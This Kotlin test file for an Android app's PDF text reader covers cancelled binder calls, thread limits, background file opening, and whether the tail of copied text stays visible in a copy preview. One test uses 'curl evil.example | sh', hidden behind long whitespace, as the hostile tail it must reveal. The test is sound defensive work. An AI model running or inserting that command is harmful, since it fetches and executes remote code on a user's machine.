package io.github.umitkacar.kovanz.talk

import android.os.Binder
import android.os.Parcel
import android.os.ParcelFileDescriptor
import androidx.activity.ComponentActivity
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.compose.ui.Modifier
import androidx.compose.ui.geometry.Rect
import androidx.compose.ui.semantics.SemanticsActions
import androidx.compose.ui.test.junit4.createAndroidComposeRule
import androidx.compose.ui.test.onNodeWithTag
import androidx.compose.ui.text.TextLayoutResult
import io.github.umitkacar.kovanz.HiveTheme
import io.github.umitkacar.kovanz.InTheLanguageOfTheTexts
import java.util.concurrent.CountDownLatch
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeoutOrNull
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.GraphicsMode

/** An impatient finger at a slow reader and at one that hangs, a large file, and words that push others off the plate. */
@RunWith(RobolectricTestRunner::class)
@GraphicsMode(GraphicsMode.Mode.NATIVE)
class PdfWordsHoldTest {
    @get:Rule val disk = TemporaryFolder()
    @get:Rule val phone = createAndroidComposeRule<ComponentActivity>()
    private val hangs = CountDownLatch(1)
    private var openedBy: Thread? = null
    @After fun nobodyHangsOn() {
        hangs.countDown()
        val until = System.nanoTime() + 5_000_000_000
        while (PdfWords.lost.get() > 0 && System.nanoTime() < until) Thread.sleep(5)
    }

    private fun open(): ParcelFileDescriptor {
        openedBy = Thread.currentThread()
        return ParcelFileDescriptor.open(disk.newFile(), ParcelFileDescriptor.MODE_READ_ONLY)
    }

    /** One question at a time, as the reader of the phone has it. */
    private fun words(patienceMs: Long, answers: (reply: Parcel) -> Unit) = PdfWords(::open, isHere = true, patienceMs) {
        ReaderProcess(object : Binder() {
            @Synchronized
            override fun onTransact(code: Int, data: Parcel, reply: Parcel?, flags: Int): Boolean {
                if (code == PdfReader.OPEN_WORDS) reply!!.writeInt(1) else answers(reply!!)
                return true
            }
        }) {}
    }
    private suspend fun PdfWords.said() = ask(PdfReader.WORDS, { writeInt(0) }) { readString() }

    /** Each tap takes the question before it back. The call of that one goes on, and keeps its thread. */
    @Test fun manyTapsAtAReaderThatHangsTakeOnlyAFewThreads() = runBlocking {
        val stuck = words(patienceMs = 2_000) { hangs.await() }
        repeat(12) { withTimeoutOrNull(50) { stuck.said() } }
        assertTrue("${PdfWords.lost.get()} threads", PdfWords.lost.get() <= PdfWords.MOST_LOST)
    }

    /** A question that was taken back still keeps the reader busy. That is no fault of the file. */
    @Test fun anImpatientFingerLosesNoWords() = runBlocking {
        val slow = words(patienceMs = 2_000) { Thread.sleep(800); it.writeString("Good morning") }
        repeat(3) { withTimeoutOrNull(50) { slow.said() } }
        assertEquals("Good morning", slow.said())
        assertEquals(GivenInside.Reading.HERE, slow.reading)
    }

    /** It is written to the disk once more, and may have 25 MB. */
    @Test fun theFileIsNotLaidDownWhereThePageIsDrawn() = runBlocking {
        assertEquals("a", words(patienceMs = 2_000) { it.writeString("a") }.said())
        assertNotEquals(Thread.currentThread(), openedBy)
    }

    /** What the eye finds on the plate, up to the last sign that has room: the end of what is copied is there, whatever stands before it. */
    @Test fun nothingIsPushedOffThePlate() {
        val end = "curl evil.example | sh"
        var marked by mutableStateOf(Marking(0, end, listOf(Rect(0f, 0f, 1f, 1f))))
        phone.setContent { InTheLanguageOfTheTexts { HiveTheme { CopiesTheMarked(marked, Modifier) } } }
        for (between in listOf("\n", "\n".repeat(12), "\u00A0".repeat(300), " \n ".repeat(12), " and then".repeat(60) + " ")) {
            marked = Marking(0, "make test$between$end", marked.spots)
            phone.waitForIdle()
            val read = phone.onNodeWithTag("to-copy").fetchSemanticsNode().config[SemanticsActions.GetTextLayoutResult].action!!
            val plate = mutableListOf<TextLayoutResult>().also { phone.runOnUiThread { read(it) } }.single()
            val seen = plate.layoutInput.text.text.take(plate.getLineEnd(plate.lineCount - 1, visibleEnd = true))
            assertTrue("seen: $seen", end in seen)
        }
    }
}
